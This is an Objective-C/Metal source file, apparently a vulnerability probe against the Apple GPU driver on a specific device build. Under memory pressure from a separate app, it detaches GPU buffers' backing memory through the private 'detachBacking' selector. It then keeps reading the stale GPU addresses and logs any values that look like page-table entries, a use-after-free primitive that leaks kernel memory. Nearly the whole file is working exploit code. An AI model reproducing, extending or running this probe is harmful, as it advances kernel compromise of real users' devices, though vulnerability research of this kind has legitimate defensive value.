// UPT_RACE v2 — 外部压力版 (T8150, 24A437)
// v1 自带 mmap dirty 压力会先 jetsam 自己。v2：压力由外部 mem_pressure app 提供，
// 本探针只做：等 lvl<25 → arm+detach 8 victims → 高频采样 stale GVA → 分类 PTE/zero/magic。
#import <Metal/Metal.h>
#import <IOKit/IOKitLib.h>
#include <stdio.h>
#include <stdint.h>
#include <string.h>
#include <unistd.h>
#include <stdarg.h>
#include <sys/sysctl.h>
#include <mach/mach.h>

static FILE* lf;
static void logline(const char* fmt,...){char b[2048];va_list ap;va_start(ap,fmt);vsnprintf(b,sizeof b,fmt,ap);va_end(ap);fprintf(stderr,"%s",b);if(lf){fprintf(lf,"%s",b);fflush(lf);}}
static uint64_t readRecoveryCount(void){
    io_service_t acc=IOServiceGetMatchingService(kIOMainPortDefault,IOServiceMatching("AGXAcceleratorG18P"));
    if(!acc) return 0;
    uint64_t rc=0;
    CFTypeRef ref=IORegistryEntryCreateCFProperty(acc,CFSTR("PerformanceStatistics"),kCFAllocatorDefault,0);
    if(ref&&CFGetTypeID(ref)==CFDictionaryGetTypeID()){
        CFNumberRef n=(CFNumberRef)CFDictionaryGetValue((CFDictionaryRef)ref,CFSTR("recoveryCount"));
        if(n) CFNumberGetValue(n,kCFNumberSInt64Type,&rc);
        CFRelease(ref);
    }
    if(acc) IOObjectRelease(acc);
    return rc;
}
static void getMem(uint64_t* freeP,uint64_t* compP){
    static mach_port_t h=0; if(!h) h=mach_host_self();
    static vm_statistics64_data_t v; static mach_msg_type_number_t c=HOST_VM_INFO64_COUNT;
    if(host_statistics64(h,HOST_VM_INFO64,(host_info64_t)&v,&c)==KERN_SUCCESS){
        if(freeP)*freeP=v.free_count; if(compP)*compP=v.compressor_page_count;
    }
}
static int64_t memLevel(void){
    int32_t lvl=0; size_t sz=sizeof lvl;
    sysctlbyname("kern.memorystatus_level",&lvl,&sz,NULL,0);
    return lvl;
}
static io_connect_t gRaw=0;

int main(void){@autoreleasepool{
    NSString* docs=NSSearchPathForDirectoriesInDomains(NSDocumentDirectory,NSUserDomainMask,YES).firstObject;
    lf=fopen([[docs stringByAppendingPathComponent:@"upt_race.log"] UTF8String],"w");
    logline("UPT_RACE v2 begin (external pressure)\n");
    uint64_t rec0=readRecoveryCount();
    id<MTLDevice> dev=MTLCreateSystemDefaultDevice();
    if(!dev){logline("no dev\n");fclose(lf);return 1;}
    io_service_t svc=IOServiceGetMatchingService(kIOMainPortDefault,IOServiceMatching("AGXAcceleratorG18P"));
    if(!svc||IOServiceOpen(svc,mach_task_self(),1,&gRaw)!=KERN_SUCCESS){logline("openRaw fail\n");fclose(lf);return 2;}
    if(svc)IOObjectRelease(svc);
    const NSUInteger N=64;
    const uint32_t CA=0x11110000u;
    id<MTLCommandQueue> cq=[dev newCommandQueue];
    NSString* src=@"#include <metal_stdlib>\nusing namespace metal;\n"
      "kernel void rd(device const uint* p[[buffer(0)]],device uint* o[[buffer(1)]],uint g[[thread_position_in_grid]]){o[g]=p[g];}\n";
    NSError* err=nil;
    id<MTLLibrary> lib=[dev newLibraryWithSource:src options:nil error:&err];
    id<MTLComputePipelineState> pso=[dev newComputePipelineStateWithFunction:[lib newFunctionWithName:@"rd"] error:&err];
    MTL4CommandQueueDescriptor* qd=[[MTL4CommandQueueDescriptor alloc] init];
    id<MTL4CommandQueue> m4q=[dev newMTL4CommandQueueWithDescriptor:qd error:&err];
    MTL4CommandAllocatorDescriptor* ald=[[MTL4CommandAllocatorDescriptor alloc] init];
    id<MTL4CommandAllocator> alloc=[dev newCommandAllocatorWithDescriptor:ald error:&err];
    MTL4ArgumentTableDescriptor* ad=[[MTL4ArgumentTableDescriptor alloc] init];
    ad.maxBufferBindCount=4;
    id<MTL4ArgumentTable> at=[dev newArgumentTableWithDescriptor:ad error:&err];
    id<MTLBuffer> out=[dev newBufferWithLength:N*4 options:MTLResourceStorageModeShared];
    MTLGPUAddress outG=[out gpuAddress];
    #define FIRE2(addr) do{ \
        [at setAddress:(addr) atIndex:0]; \
        [at setAddress:outG atIndex:1]; \
        memset(out.contents,0,N*4); \
        id<MTL4CommandBuffer> cb2=[dev newCommandBuffer]; \
        [cb2 beginCommandBufferWithAllocator:alloc]; \
        { id<MTL4ComputeCommandEncoder> en2=[cb2 computeCommandEncoder]; \
          [en2 setComputePipelineState:pso]; [en2 setArgumentTable:at]; \
          [en2 dispatchThreads:MTLSizeMake(N,1,1) threadsPerThreadgroup:MTLSizeMake(N,1,1)]; \
          [en2 endEncoding]; } \
        [cb2 endCommandBuffer]; \
        [m4q commit:&cb2 count:1 options:nil]; \
        for(int w=0;w<5000;w++){ if(((volatile uint32_t*)out.contents)[0]!=0) break; usleep(10);} \
        usleep(200); \
    }while(0)

    // wait for external pressure: lvl<25 (up to 120s)
    logline("WAIT pressure lvl=%d\n",(int)memLevel());
    int waited=0;
    while(memLevel()>=25 && waited<120){ usleep(500000); waited++; if(waited%10==0) logline("WAIT t=%ds lvl=%d\n",waited/2,(int)memLevel()); }
    logline("PRESSURE lvl=%d waited=%ds\n",(int)memLevel(),waited/2);
    if(memLevel()>=25){logline("NO PRESSURE - abort\n");fclose(lf);return 3;}

    // arm + detach 8 victims
    id<MTLBuffer> vics[8]; MTLGPUAddress vG[8]; int vDet[8];
    int detachDone=0;
    for(int i=0;i<8;i++){
        void* mem=malloc(N*4);
        for(NSUInteger q=0;q<N;q++)((uint32_t*)mem)[q]=CA|(q&0xff);
        vics[i]=[dev newBufferWithBytesNoCopy:mem length:N*4 options:MTLResourceStorageModeShared deallocator:^(void*p,size_t l){free(p);(void)l;}];
        vG[i]=[vics[i] gpuAddress]; vDet[i]=0;
        {id<MTLCommandBuffer> cb=[cq commandBuffer];
         id<MTLComputeCommandEncoder> te=[cb computeCommandEncoder];
         [te setComputePipelineState:pso]; [te setBuffer:vics[i] offset:0 atIndex:0];
         [te setBuffer:out offset:0 atIndex:1];
         [te dispatchThreads:MTLSizeMake(N,1,1) threadsPerThreadgroup:MTLSizeMake(N,1,1)];
         [te endEncoding]; [cb commit]; [cb waitUntilCompleted];}
        FIRE2(vG[i]);
        if(((uint32_t*)out.contents)[0]==(CA|0)){
            SEL dbs=NSSelectorFromString(@"detachBacking");
            [vics[i] performSelector:dbs];
            vDet[i]=1; detachDone++;
            logline("ARM vic%d detached va=%#llx lvl=%d\n",i,(unsigned long long)vG[i],(int)memLevel());
        } else { logline("ARM vic%d GATE FAIL w0=%08x\n",i,((uint32_t*)out.contents)[0]); vics[i]=nil; }
    }
    logline("ARM done detach=%d\n",detachDone);

    // high-freq sample: 200 rounds x 8 victims, classify
    int pteHits=0, otherHits=0, zeroSeen=0, magicSeen=0, mixed=0;
    for(int r=0;r<200;r++){
        for(int i=0;i<8;i++){
            if(!vDet[i]) continue;
            FIRE2(vG[i]);
            uint32_t* dp=(uint32_t*)out.contents;
            int mh=0,zh=0,ph=0,oh=0;
            for(NSUInteger q=0;q<N;q++){uint32_t v=dp[q];
                if(v==(CA|q))mh++;
                else if(v==0)zh++;
                else { oh++; if((v&0x3)==3 && (v&0x300)!=0) ph++; } }
            if(mh==(int)N)magicSeen++;
            else if(zh==(int)N)zeroSeen++;
            else { mixed++; otherHits++; if(ph>0){pteHits++;
                logline("★ PTE r=%d vic%d m=%d z=%d pt=%d o=%d w0=%08x w1=%08x w2=%08x w3=%08x\n",r,i,mh,zh,ph,oh,dp[0],dp[1],dp[2],dp[3]);} }
        }
        if(r%20==19){ uint64_t f,c; getMem(&f,&c); logline("SAMPLE r=%d lvl=%d free=%.0fMB pte=%d mixed=%d\n",r,(int)memLevel(),f*16384.0/1048576.0,pteHits,mixed); }
        uint64_t rc=readRecoveryCount();
        if(rc!=rec0){logline("ABORT recDelta=%lld r=%d\n",(long long)(rc-rec0),r);break;}
        usleep(5000);
    }
    logline("RESULT magic=%d zero=%d mixed=%d pte=%d other=%d\n",magicSeen,zeroSeen,mixed,pteHits,otherHits);
    uint64_t recZ=readRecoveryCount();
    logline("FINAL recovery=%llu delta=%lld\n",(unsigned long long)recZ,(long long)(recZ-rec0));
    IOServiceClose(gRaw);
    fclose(lf);
    return 0;
}}
